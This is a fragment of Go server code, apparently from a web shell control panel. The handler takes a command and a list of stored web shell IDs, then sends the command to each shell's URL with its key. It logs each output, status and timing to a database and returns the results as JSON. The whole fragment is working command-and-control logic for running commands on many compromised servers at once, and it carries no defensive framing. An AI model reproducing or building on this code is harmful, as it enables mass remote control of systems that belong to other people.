	if strings.TrimSpace(body.Command) == "" || len(body.IDs) == 0 {
		writeErr(w, 400, "command and ids are required")
		return
	}
	type batchResult struct {
		ShellID    int64  `json:"shell_id"`
		Name       string `json:"name"`
		HTTPStatus int    `json:"http_status"`
		Output     string `json:"output"`
		Error      string `json:"error"`
		ElapsedMs  int64  `json:"elapsed_ms"`
	}
	out := make([]batchResult, 0, len(body.IDs))
	for _, sid := range body.IDs {
		shell, err := pg.GetWebShell(sid)
		if err != nil || shell == nil {
			out = append(out, batchResult{ShellID: sid, Error: "shell not found"})
			continue
		}
		if shell.URL == "" {
			out = append(out, batchResult{ShellID: sid, Name: shell.Name, Error: "no URL recorded"})
			continue
		}
		started := time.Now()
		status, output, runErr := runShellParams(shell.URL, shell.ShellKey,
			url.Values{"a": {"cmd"}, "cmd": {body.Command}})
		elapsed := time.Since(started).Milliseconds()
		errMsg := ""
		if runErr != nil {
			errMsg = runErr.Error()
		}
		_, _ = pg.AddShellCommand(shell.ID, body.Command, output, status, elapsed, errMsg)
		out = append(out, batchResult{
			ShellID: sid, Name: shell.Name, HTTPStatus: status, Output: output, Error: errMsg, ElapsedMs: elapsed,
		})
	}
	writeJSON(w, 200, map[string]any{"results": out})
}
